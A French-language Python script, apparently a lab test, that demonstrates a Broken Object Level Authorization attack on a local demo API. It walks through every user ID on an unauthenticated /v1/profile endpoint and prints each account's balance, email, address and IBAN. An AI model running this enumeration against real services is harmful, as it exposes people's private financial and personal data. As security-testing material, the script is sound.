#!/usr/bin/env python3
"""
ATTAQUE BOLA - VERSION DYNAMIQUE (Données réelles)

BOLA = Broken Object Level Authorization

Vulnérabilité: Un utilisateur avec un compte peut accéder aux données
des autres utilisateurs juste en changeant l'ID dans l'URL.

Utilise les VRAIS utilisateurs et VRAIES données du système!
"""

import requests
import json
import sys

BASE_URL = "http://127.0.0.1:8000"

def load_real_users():
    """Charger les vrais utilisateurs depuis la base de données JSON"""
    try:
        with open("data/users.json", "r") as f:
            data = json.load(f)
            users = {}
            for user_id, user_info in data.items():
                users[user_id] = {
                    "username": user_info.get("username"),
                    "balance": user_info.get("balance"),
                    "email": user_info.get("email"),
                    "address": user_info.get("address"),
                    "iban": user_info.get("iban")
                }
            return users
    except:
        print("❌ Impossible de charger les données des utilisateurs")
        return None

def test_bola_dynamic():
    print("\n" + "="*70)
    print("  ATTAQUE BOLA - VERSION DYNAMIQUE (Données réelles)")
    print("="*70)
    
    # Charger les vrais utilisateurs
    print("\n📂 Chargement des vrais utilisateurs du système...")
    users = load_real_users()
    
    if not users:
        return False
    
    print(f"✅ {len(users)} utilisateurs trouvés\n")
    
    # Afficher les utilisateurs disponibles
    print("Utilisateurs RÉELS du système:\n")
    user_list = sorted(users.keys())
    for uid in user_list:
        user = users[uid]
        print(f"  {uid}. {user['username']:15} | Solde réel: {user['balance']} FCFA")
    
    print("")
    your_id = input("Votre ID de compte: ").strip()
    
    if your_id not in users:
        print("❌ ID invalide")
        return False
    
    your_username = users[your_id]["username"]
    
    print(f"\n✅ Test BOLA en tant que {your_username} (user {your_id})\n")
    print("Tentative d'accès à TOUS les profils en V1 (pas d'authentification)...\n")
    print("="*70 + "\n")
    
    accessible_count = 0
    results = []
    
    # Essayer d'accéder à TOUS les profils
    for target_id in sorted(user_list):
        print(f"Test accès user {target_id}: ", end="", flush=True)
        
        resp = requests.get(f"{BASE_URL}/v1/profile/{target_id}")
        
        if resp.status_code == 200:
            data = resp.json()
            is_own = target_id == your_id
            
            marker = "✅ (MON COMPTE)" if is_own else "🚨 ACCESSIBLE!"
            print(marker)
            
            print(f"  ├─ Username:  {data.get('username')}")
            print(f"  ├─ Balance:   {data.get('balance')} FCFA")
            print(f"  ├─ Email:     {data.get('email')}")
            print(f"  ├─ Address:   {data.get('address')}")
            print(f"  └─ IBAN:      {data.get('iban')}")
            
            results.append({
                "user_id": target_id,
                "username": data.get("username"),
                "balance": data.get("balance"),
                "email": data.get("email"),
                "address": data.get("address"),
                "iban": data.get("iban"),
                "accessible": not is_own
            })
            
            if not is_own:
                accessible_count += 1
        elif resp.status_code == 403:
            print(f"❌ Accès refusé (403 Forbidden)")
        elif resp.status_code == 401:
            print(f"❌ Non authentifié (401 Unauthorized)")
        else:
            print(f"❌ Erreur ({resp.status_code})")
        
        print()
    
    # Résumé
    print("="*70)
    print("RÉSULTAT FINAL:")
    print("="*70 + "\n")
    
    if accessible_count > 0:
        print(f"🚨 VULNÉRABILITÉ CONFIRMÉE!\n")
        print(f"✗ Accès non-autorisé à {accessible_count}/{len(users) - 1} autres comptes")
        print(f"✗ Vous pouviez voir les données privées SANS authentification!")
        print(f"✗ Données sensibles exposées: balance, email, adresse, IBAN\n")
        
        print(f"Comptes compromis:")
        for r in results:
            if r["accessible"]:
                print(f"\n  📋 {r['username']} (user {r['user_id']})")
                print(f"     Balance: {r['balance']} FCFA")
                print(f"     Email: {r['email']}")
                print(f"     Adresse: {r['address']}")
                print(f"     IBAN: {r['iban']}")
        
        print(f"\n{'='*70}")
        print(f"💡 Cette attaque utilise les VRAIS utilisateurs et VRAIES données!")
        print(f"{'='*70}\n")
        return True
    else:
        print(f"✅ PROTECTION FONCTIONNELLE\n")
        print(f"✓ Seul votre propre profil est accessible")
        print(f"✓ Les autres comptes sont protégés par l'authentification")
        print(f"{'='*70}\n")
        return False

if __name__ == "__main__":
    try:
        success = test_bola_dynamic()
        sys.exit(0 if success else 1)
    except KeyboardInterrupt:
        print("\n\n👋 Interruption détectée")
        sys.exit(1)
